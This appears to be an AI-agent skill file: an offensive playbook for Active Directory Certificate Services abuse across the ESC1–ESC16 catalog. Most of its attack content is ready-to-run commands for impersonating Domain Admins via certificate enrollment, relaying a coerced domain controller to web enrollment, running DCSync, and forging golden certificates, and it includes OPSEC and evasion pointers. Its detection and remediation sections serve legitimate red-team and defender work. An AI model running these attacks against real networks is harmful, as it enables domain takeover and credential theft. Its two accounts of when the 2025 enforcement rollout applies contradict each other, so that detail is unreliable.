---
name: godmode-adcs-abuse
description: "Active Directory Certificate Services (AD CS) abuse for authorized engagements: enumerate vulnerable CAs and templates with Certipy and Certify, then exploit the full ESC catalog (ESC1-ESC16) — enrollee-supplied SAN (ESC1), Any-Purpose/Enrollment-Agent EKU (ESC2/ESC3), template/PKI-object/CA-ACL abuse (ESC4/ESC5/ESC7), EDITF_ATTRIBUTESUBJECTALTNAME2 (ESC6), NTLM relay to web enrollment and ICPR RPC (ESC8/ESC11), weak/no security-extension and Schannel mapping (ESC9/ESC10), issuance-policy-to-group (ESC13), weak explicit mapping (ESC14), EKUwu application-policy injection CVE-2024-49019 (ESC15), and CA-wide security-extension disable (ESC16). Covers certificate theft/persistence, PKINIT, golden certificates, and 2025 enforcement. Load when AD CS is in scope or certipy find shows a vulnerable template."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "AD Certificate Services (PKI)"
severity: critical
difficulty: advanced
triggers:
  - "adcs abuse"
  - "ad cs certificate services"
  - "esc1 esc8 esc9"
  - "certipy"
  - "certify"
  - "ekuwu esc15"
  - "ntlm relay web enrollment"
  - "certificate privilege escalation"
  - "szoid_ntds_ca_security_ext"
tags:
  - active-directory
  - adcs
  - pki
  - privilege-escalation
  - ntlm-relay
mitre:
  - T1649
  - T1550.003
  - T1556
  - T1098
  - T1557.001
cwe:
  - CWE-295
  - CWE-269
  - CWE-284
tools:
  - certipy
  - certify
  - ntlmrelayx
  - rubeus
  - bloodhound-ce
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-delegation-abuse
  - godmode-ad-acl-abuse
  - godmode-dcsync-dcshadow
  - godmode-ad-persistence
  - godmode-netexec
authorization: required
sources:
  - title: "SpecterOps — Certified Pre-Owned (original ESC1-ESC8 whitepaper)"
    url: "https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf"
    date: "2021-06"
    kind: research
  - title: "Certipy Wiki — Privilege Escalation (ESC1-ESC17)"
    url: "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation"
    kind: docs
  - title: "Certipy — tool"
    url: "https://github.com/ly4k/Certipy"
    kind: tool
  - title: "TrustedSec — EKUwu: Not just another AD CS ESC (ESC15 / CVE-2024-49019)"
    url: "https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc"
    date: "2024-10"
    kind: research
  - title: "The Hacker Recipes — AD CS attacks"
    url: "https://www.thehacker.recipes/ad/movement/adcs"
    kind: research
  - title: "GhostPack Certify — docs"
    url: "https://github.com/GhostPack/Certify"
    kind: tool
  - title: "Microsoft — KB5014754 certificate-based authentication changes (strong mapping)"
    url: "https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16"
    kind: advisory
---

# AD Certificate Services (AD CS) Abuse

AD CS issues certificates that Active Directory trusts for authentication (PKINIT/Schannel). A single misconfigured certificate template or CA setting lets a low-privileged user enroll a certificate *as* a Domain Admin or Domain Controller — and certificates survive password resets, making this both an escalation and a persistence play. SpecterOps catalogued these as **ESC** (Escalation) techniques; the catalog now runs ESC1-ESC16 (ESC17 added in recent Certipy). This is one of the highest-impact, most common AD findings.

> **Authorization:** Certificate enrollment, SAN injection, and NTLM relay directly impersonate privileged accounts and can mint domain-takeover credentials. Only run inside written scope. Request client-auth certs, prove impersonation with a safe read, and clean up enrolled certs/relay changes. Golden-certificate / CA-key theft is domain-takeover persistence — treat as destructive and get explicit approval. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find the CAs and vulnerable templates** — `certipy find -vulnerable`.
2. **Match each flagged ESC to its exploit** (table below). Note the DC `StrongCertificateBindingEnforcement` level and 2025 enforcement state — it decides which ESC still works standalone.
3. **Enroll** the certificate (or relay to enrollment), supplying UPN/SID/SAN/application-policies as the ESC requires.
4. **Authenticate** with the PFX via PKINIT (`certipy auth`) → get a TGT + the target's NT hash, or an LDAP/Schannel shell.
5. **Escalate** (impersonate DA / DC$ → DCSync) or **persist** (store the cert; it outlives password changes).
6. **Report** the exact template/CA setting and remediation; clean up.

---

## Enumeration

```bash
# Certipy (Linux) — the standard. Dumps every CA, template, ACL, and flags ESC1-ESC16.
certipy find -u user@domain.local -p 'pass' -dc-ip DC_IP -stdout -vulnerable
# Full JSON/BloodHound output for analysis
certipy find -u user@domain.local -p 'pass' -dc-ip DC_IP -bloodhound
# Kerberos auth
certipy find -u user@domain.local -k -no-pass -dc-ip DC_IP -vulnerable
```

```powershell
# Certify (Windows)
Certify.exe find /vulnerable
Certify.exe cas            # list CAs, flags (EDITF_ATTRIBUTESUBJECTALTNAME2 = ESC6), web enrollment
```

Read the `certipy find` output for: `[!] Vulnerabilities` per template (ESC labels), `Enrollee Supplies Subject`, `Requires Manager Approval`, `Authorized Signatures Required`, EKUs, enrollment rights (who can enroll), `User Specified SAN` (ESC6), `Disabled Extensions` containing `1.3.6.1.4.1.311.25.2` (ESC16), and Web/RPC enrollment endpoints (ESC8/ESC11).

---

## The ESC Catalog — Decision Table

| ESC | Misconfiguration (one line) | Core exploit |
|---|---|---|
| **ESC1** | Template: Enrollee-supplies-subject + client-auth EKU + no manager approval, low-priv enroll | `certipy req ... -upn administrator@d -sid <DA-SID>` → `auth` |
| **ESC2** | Template has Any-Purpose EKU (or no EKU) → usable as enrollment agent | enroll, then request on-behalf-of (like ESC3) |
| **ESC3** | Certificate-Request-Agent EKU enrollable by low-priv | enroll agent cert → `-on-behalf-of 'DOMAIN\Administrator'` |
| **ESC4** | Write rights over a template object | `certipy template -write-default-configuration` → make it ESC1 → exploit → revert |
| **ESC5** | Weak ACLs on PKI objects (NTAuth, CA object, AIA/CDP) | compromise CA key → `certipy forge` golden cert |
| **ESC6** | CA has `EDITF_ATTRIBUTESUBJECTALTNAME2` → requester injects SAN on any template | request with `-upn`/`-sid` (combine w/ ESC9/16 under enforcement) |
| **ESC7** | Low-priv holds `ManageCA`/`ManageCertificates` on the CA | add self as officer → enable SubCA/approve → issue; or ESC8 self-relay |
| **ESC8** | NTLM relay to **HTTP(S) web enrollment** (no EPA/channel binding) | coerce DC → `certipy relay -target http://ca` → DC cert → DCSync |
| **ESC9** | Template flag `CT_FLAG_NO_SECURITY_EXTENSION` (no SID ext) | set victim UPN=target, enroll, auth (weak mapping) |
| **ESC10** | DC Schannel `CertificateMappingMethods` weak (UPN bit) | set victim UPN=`dc$@d`, enroll User, auth to LDAPS as DC |
| **ESC11** | CA `IF_ENFORCEENCRYPTICERTREQUEST` off → relay to **ICPR RPC** | `certipy relay -target rpc://ca` |
| **ESC13** | Template issuance-policy OID linked to a group (`msDS-OIDToGroupLink`) | enroll → auth → TGT carries the group SID |
| **ESC14** | Weak/writable explicit mapping (`altSecurityIdentities`) | write mapping / enroll matching cert → auth as target |
| **ESC15** | **EKUwu** (CVE-2024-49019): V1 enrollee-supplies-subject template accepts attacker Application Policies | `certipy req ... -application-policies 'Client Authentication'` |
| **ESC16** | CA-wide: SID security extension (`1.3.6.1.4.1.311.25.2`) on the CA `DisableExtensionList` | weak UPN mapping on *every* template, like domain-wide ESC9 |

ESC1, ESC6, ESC8, ESC9/16, and ESC11 are the most frequently found and highest-impact. Start there.

---

## Exploitation — Core Techniques

### ESC1 — Enrollee-supplied SAN (the classic)

```bash
# find the DA SID from recon (needed for strong mapping)
# request a cert for the target identity on the vulnerable template
certipy req -u user@domain.local -p 'pass' -dc-ip DC_IP -target ca.domain.local \
  -ca 'CORP-CA' -template 'VulnTemplate' -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500'
# authenticate via PKINIT -> TGT + NT hash of administrator
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# For a machine target, request with -dns instead of -upn (impersonate DC$ -> DCSync)
certipy req ... -template VulnTemplate -dns dc.domain.local -sid '<DC-SID>'
```

### ESC3 — Enrollment Agent

```bash
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'EnrollAgent'           # agent cert
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'User' \
  -pfx attacker.pfx -on-behalf-of 'DOMAIN\Administrator'                       # cert as admin
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

### ESC4 — Writable template → make it ESC1

```bash
certipy template -u user@d -p pass -template 'SecureFiles' -write-default-configuration  # weaken (v5)
certipy req ... -template 'SecureFiles' -upn administrator@d -sid <DA-SID>                # exploit as ESC1
certipy template -u user@d -p pass -template 'SecureFiles' \
  -write-configuration SecureFiles.json -no-save                                         # RESTORE from saved config (v5)
```

Flags are Certipy **v5**. `-write-default-configuration` saves the current template to `<name>.json` before overwriting it. Restore with `-write-configuration <name>.json -no-save` (the `-no-save` stops Certipy re-backing up the weakened template). In Certipy **v4** the equivalents were `-save-old` (save) and `-configuration <file>.json` (restore); do not mix v4 and v5 flags.

### ESC6 — CA accepts arbitrary SAN

```bash
# EDITF_ATTRIBUTESUBJECTALTNAME2 lets you add a SAN to ANY template you can enroll.
# Under full enforcement (binding=2), the SID extension wins, so combine with ESC9/ESC16:
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'User' \
  -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500'
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

### ESC7 — ManageCA / ManageCertificates

```bash
certipy ca -u user@d -p pass -ca 'CORP-CA' -add-officer attacker        # become cert manager
certipy ca -u user@d -p pass -ca 'CORP-CA' -enable-template 'SubCA'      # enable SubCA
certipy req ... -template SubCA -upn administrator@d -sid <DA-SID>       # request (will be pending)
certipy ca -u user@d -p pass -ca 'CORP-CA' -issue-request <ReqId>        # approve as officer
certipy req ... -retrieve <ReqId>                                       # retrieve issued cert
```

### ESC8 — NTLM relay to Web Enrollment

The flagship domain-takeover-from-nothing chain. Relay a **coerced DC machine account** to the CA's HTTP(S) enrollment endpoint, obtain a DC certificate, then PKINIT as the DC and DCSync.

```bash
# 1. Start the relay targeting web enrollment (request a DC template)
certipy relay -target 'http://ca.domain.local' -template 'DomainController'
#    (ntlmrelayx alternative: ntlmrelayx.py -t http://ca/certsrv/certfnsh.asp -smb2support --adcs --template DomainController)
# 2. Coerce the DC to authenticate to you (see godmode-delegation-abuse for coercion)
PetitPotam.py -u user -p pass -d domain.local <attacker-ip> <dc-ip>
#    or: coercer coerce -u user -p pass -d domain.local -t dc -l <attacker-ip>
# 3. Relay yields dc.pfx -> authenticate as DC$ and dump the domain
certipy auth -pfx 'dc.pfx' -dc-ip DC_IP            # TGT as DC$
secretsdump.py -k -no-pass domain.local/'dc$'@dc.domain.local    # DCSync
```

Vulnerable when web enrollment accepts NTLM and **EPA/channel binding is off** (Server 2025 enables EPA by default for new installs). HTTPS endpoints without EPA are still relayable.

### ESC9 / ESC16 — Missing SID security extension (UPN mapping)

ESC9 = a single template with `CT_FLAG_NO_SECURITY_EXTENSION`; ESC16 = the CA omits the SID extension on **every** certificate (OID `1.3.6.1.4.1.311.25.2` on `DisableExtensionList`). Both fall back to weak UPN mapping.

```bash
# Scenario A (StrongCertificateBindingEnforcement 0 or 1): UPN manipulation
certipy account -u attacker@d -p pass -dc-ip DC_IP -user victim read                 # save current UPN
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'administrator' -user victim update
# (if you need victim creds: certipy shadow auto -account victim ...  -> see godmode-ad-acl-abuse)
export KRB5CCNAME=victim.ccache
certipy req -k -dc-ip DC_IP -target ca.domain.local -ca 'CORP-CA' -template 'User'   # ESC9 template, or any for ESC16
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'victim@domain.local' -user victim update  # RESTORE
certipy auth -dc-ip DC_IP -pfx administrator.pfx -username administrator -domain domain.local
# Scenario B (works under full enforcement = 2, via ESC6 SAN-SID):
certipy req -u attacker@d -p pass -ca 'CORP-CA' -template 'User' \
  -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500'
```

### ESC15 — EKUwu application-policy injection (CVE-2024-49019)

Unpatched (pre-Nov-2024) CAs with a **V1 "Enrollee supplies subject"** template accept attacker-supplied **Application Policies**, letting you inject Client Authentication (or Certificate Request Agent) onto a cert that wasn't meant to have it.

```bash
# Inject Client Authentication on a Schema-Version-1 template (e.g. WebServer)
certipy req -u user@d -p pass -dc-ip DC_IP -target ca.domain.local -ca 'CORP-CA' \
  -template 'WebServer' -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500' \
  -application-policies 'Client Authentication'
certipy auth -pfx administrator.pfx -dc-ip DC_IP -ldap-shell
# Or inject Certificate Request Agent to then do on-behalf-of (ESC3-style):
certipy req ... -template 'WebServer' -application-policies 'Certificate Request Agent'
```

---

## 2025 Strong-Mapping Enforcement (why ESC9/ESC16 may or may not work)

Since **KB5014754** (May 2022, CVE-2022-26923 "Certifried"), DCs embed the account SID in a security extension (`szOID_NTDS_CA_SECURITY_EXT`, OID `1.3.6.1.4.1.311.25.2`) and the KDC prefers it for PKINIT mapping. The registry key `StrongCertificateBindingEnforcement` controls behavior:

- **0** = disabled (weak mapping; ESC9/10/16 UPN tricks work freely).
- **1** = compatibility (default for years; weak mapping still possible if SID ext absent).
- **2** = full enforcement (weak UPN mapping blocked).

Microsoft's rollout per KB5014754: Compatibility mode from **May 10, 2022**; the **Feb 11, 2025** security update moved domain controllers to **Full Enforcement** (any DC with no `StrongCertificateBindingEnforcement` value set defaults to 2 — this is not limited to new domains); from **Sept 9, 2025** the registry key is no longer honored, so Compatibility mode can no longer be restored. Under full enforcement, ESC9/ESC16 **Scenario A (UPN)** is blocked; the remaining route is **Scenario B** — combine with **ESC6** to inject the SID into a SAN URL (`tag:microsoft.com,2022-09-14:sid:<SID>`) so a valid SID is present without the real extension. Always check the DC's enforcement level before choosing the scenario.

---

## Certificate Theft & Golden-Certificate Persistence

- **Steal existing certs/keys** from a compromised host: `certipy` can parse DPAPI-protected user certs; Mimikatz `crypto::certificates /export`. A stolen client-auth cert authenticates until it expires — surviving password resets.
- **Golden Certificate:** with the **CA private key** (ESC5, or local admin on the CA), forge arbitrary client-auth certs for any principal — domain-wide, long-lived persistence.

```bash
certipy ca -u user@d -p pass -ca 'CORP-CA' -backup                 # (ESC5/CA compromise) export CA key
certipy forge -ca-pfx CORP-CA.pfx -upn administrator@domain.local -sid 'S-1-5-21-...-500'
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

Golden certificates are domain-takeover persistence — see `godmode-ad-persistence`; treat as destructive and get explicit approval.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-10 | **ESC15 / EKUwu (CVE-2024-49019)** — application-policy injection on V1 templates | Unpatched CAs (pre-Nov-2024) | TrustedSec; `-application-policies` in Certipy |
| 2025 | **ESC16** — CA-wide SID-extension disable | CAs with OID on DisableExtensionList | Certipy wiki; behaves like domain-wide ESC9 |
| 2025-02/09 | **StrongCertificateBindingEnforcement = 2** default (new domains Feb; existing Sept) | Patched DCs | blocks ESC9/16 Scenario A; use ESC6+SID SAN (Scenario B) |
| 2022 | **Certifried (CVE-2022-26923)** — machine-account cert → DC impersonation | Pre-KB5014754 | origin of the SID security extension |
| 2025-06 | **NTLM reflection (CVE-2025-33073)**: coerced auth is reflected back to the victim's own SMB client via a crafted (marshaled) target name — local SYSTEM, not a cross-protocol relay | Hosts without SMB signing | pair with coercion in `godmode-delegation-abuse` |
| 2025-08 | **Certify 2.0** (SpecterOps) — rewritten C# enumeration now parses the CA config needed to flag newer ESCs (ESC11/ESC16) that Certify 1.0 missed | Windows operators | parity with Certipy's ESC coverage |
| 2025 | **Certipy v5.x** — supports detection/exploitation across ESC1–ESC17; `auth -ldap-shell` acts over LDAP without a TGT | Current tooling | confirm `certipy <cmd> -h` for your build's flags |
| 2025-09 | **Strong-mapping opt-out ends** — after the Sept 2025 update Microsoft no longer honors the `StrongCertificateBindingEnforcement` registry opt-out on patched DCs | Patched DCs | ESC9/10/16 Scenario A (UPN) dead; use ESC6 + SID SAN (Scenario B) |

Verify every CVE and affected version against the vendor advisory before reporting. CVE-2024-49019 (ESC15) and CVE-2022-26923 (Certifried) are confirmed advisories; ESC13/14/16 are SpecterOps/Certipy-catalogued misconfigurations, not CVEs.

---

## Command Arsenal

The core-technique commands above cover ESC1/3/4/6/7/8/9/15/16. The **full, copy-paste command arsenal** — every ESC (ESC1–ESC16) with its exact `certipy find`/`req`/`auth`/`ca`/`template`/`relay`/`account`/`forge`/`shadow` invocation, the Certify (Windows) equivalents, coercion pairings for ESC8/11, certificate-theft and golden-cert persistence, and the `certipy find` output fields that flag each ESC — is in [`arsenal.md`](arsenal.md). Load it when a specific ESC is in play.

## Bypass Playbook / OPSEC

The AD CS evasion game is **strong-mapping enforcement awareness** (which ESC still works standalone), EPA/channel-binding checks before relaying, SID-correctness, and cert/relay cleanup. The full playbook — the enforcement-level → viable-ESC decision matrix, ESC6+SID-SAN under binding=2, EPA/HTTPS relay prerequisites, enrolled-cert persistence hygiene, honeytoken-template awareness, and tying each ESC to its 4886/4887/4768-PKINIT/Kdcsvc-39/41 observable — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- Request a client-auth cert for a privileged target, `certipy auth` to get the **TGT + NT hash**, and prove it with a single authenticated read (`whoami`/LDAP query) — do **not** proceed to DCSync/CA-key theft unless explicitly in scope.
- Screenshot the vulnerable `certipy find` line, the enrollment, and the successful authentication.
- **Clean up:** revoke/let-expire enrolled certs, restore any template (ESC4) or UPN (ESC9/16) or CA officer (ESC7) changes, stop relays. Note enrolled cert serials so the client can revoke.

## Detection / Defender View

- **CA audit events (enable "Issued" + "Request" auditing on the CA):** Event **4886** (cert request received) and **4887** (cert issued) — hunt for client-auth certs issued to accounts that don't normally enroll, or with a SAN/UPN not matching the requester. **4899/4898** for template changes (ESC4).
- **Authentication tells:** Event **4768** (TGT) via **PKINIT** for a user/computer that normally uses passwords; a TGT request where the certificate's subject ≠ account. **Event 39/41 (Kdcsvc)** on DCs flags certificates with no strong SID mapping (the signals that drove the 2022 patch).
- **ESC8/ESC11 relay:** coercion traffic (MS-EFSRPC/MS-RPRN) to a DC then an inbound enrollment from the DC's machine account; monitor web-enrollment (`/certsrv/`) IIS logs for NTLM auth from machine accounts.
- **Directory:** Event **5136** writes to `msPKI-*` template attributes, `altSecurityIdentities` (ESC14), `msDS-OIDToGroupLink` (ESC13), or the CA's `DisableExtensionList` (ESC16).
- **Honeytokens:** a decoy enrollable template or a monitored "golden" CA — any enrollment is high-fidelity.
- **Tooling:** SpecterOps **PSPKIAudit** / Certipy's own `find` run defensively; BloodHound CE models ADCS edges.

## Remediation

- **Fix templates:** set subject to "Build from AD information" (kill ESC1/ESC15), remove Any-Purpose/Enrollment-Agent EKUs where unneeded (ESC2/ESC3), require **manager approval** / authorized signatures on sensitive templates, and restrict Enroll to the principals that actually need it.
- **Remove `EDITF_ATTRIBUTESUBJECTALTNAME2`** (ESC6): `certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2` then restart `certsvc`.
- **ESC8/11:** enable **EPA (channel binding) = Required** and HTTPS-only on web enrollment, disable NTLM there, and set `certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST` (RPC encryption). Remove unused web enrollment.
- **ESC16:** remove the SID OID from the disable list — `certutil -setreg policy\DisableExtensionList -1.3.6.1.4.1.311.25.2` then restart `certsvc`.
- **Enforce `StrongCertificateBindingEnforcement = 2`** and strong `CertificateMappingMethods` (0x18) on DCs (ESC9/10/16).
- **Lock ACLs** on CA objects, templates, NTAuth, and the CA host (ESC4/5/7); protect the CA private key (HSM).
- Audit with **PSPKIAudit**; enable CA issuance auditing and alert on anomalous client-auth issuance.

## Engagement Cheatsheet

```bash
# 1. Enumerate
certipy find -u user@domain.local -p pass -dc-ip DC_IP -vulnerable -stdout
# 2. ESC1 (classic)
certipy req -u user@d -p pass -ca CORP-CA -template Vuln -upn administrator@d -sid <DA-SID>
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# 3. ESC8 (relay a coerced DC -> domain)
certipy relay -target http://ca.domain.local -template DomainController
PetitPotam.py -u user -p pass -d domain.local <atk-ip> <dc-ip>
certipy auth -pfx dc.pfx -dc-ip DC_IP ; secretsdump.py -k -no-pass 'domain.local/dc$'@dc
# 4. ESC15 (EKUwu)
certipy req ... -template WebServer -upn administrator@d -sid <DA-SID> -application-policies 'Client Authentication'
# 5. ESC9/16 (check binding level first; Scenario B under enforcement)
certipy req ... -template User -upn administrator@d -sid <DA-SID>   # with ESC6
# 6. Prove impact with one authenticated read; RESTORE templates/UPNs/officers; revoke certs
```

## Pitfalls & OPSEC

- **Enrolled certs persist** past password resets — note serials and ensure the client revokes them; they are accidental persistence otherwise.
- **Get the SID right.** Under strong mapping you must pass the correct `-sid`; a wrong/absent SID fails with an object-SID mismatch.
- **Check enforcement before ESC9/16** — under binding=2, Scenario A (UPN) is dead; you need ESC6 + SID SAN (Scenario B). Don't burn time on the wrong path.
- **ESC8/11 need a coercion primitive and an unsigned/unprotected endpoint** — confirm EPA is off and NTLM accepted first.
- **Restore everything** you changed (templates via saved JSON, victim UPNs, CA officers, DisableExtensionList).
- **Clock skew** breaks PKINIT — sync to the DC.
- **ESC5/golden certificate = domain persistence** — out of scope by default; get written approval.

## Key References

- ATT&CK: T1649 (steal/forge auth certificates), T1550.003 (Pass the Ticket), T1556 (modify auth process), T1098, T1557.001 (NTLM relay). CWE-295, CWE-269, CWE-284.
- SpecterOps — Certified Pre-Owned — https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf
- Certipy Wiki (ESC1-ESC17) — https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation ; Certipy — https://github.com/ly4k/Certipy
- TrustedSec — EKUwu / ESC15 (CVE-2024-49019) — https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc
- The Hacker Recipes — AD CS — https://www.thehacker.recipes/ad/movement/adcs
- GhostPack Certify — https://github.com/GhostPack/Certify
- Microsoft KB5014754 (strong certificate mapping) — https://support.microsoft.com/en-us/topic/kb5014754-...
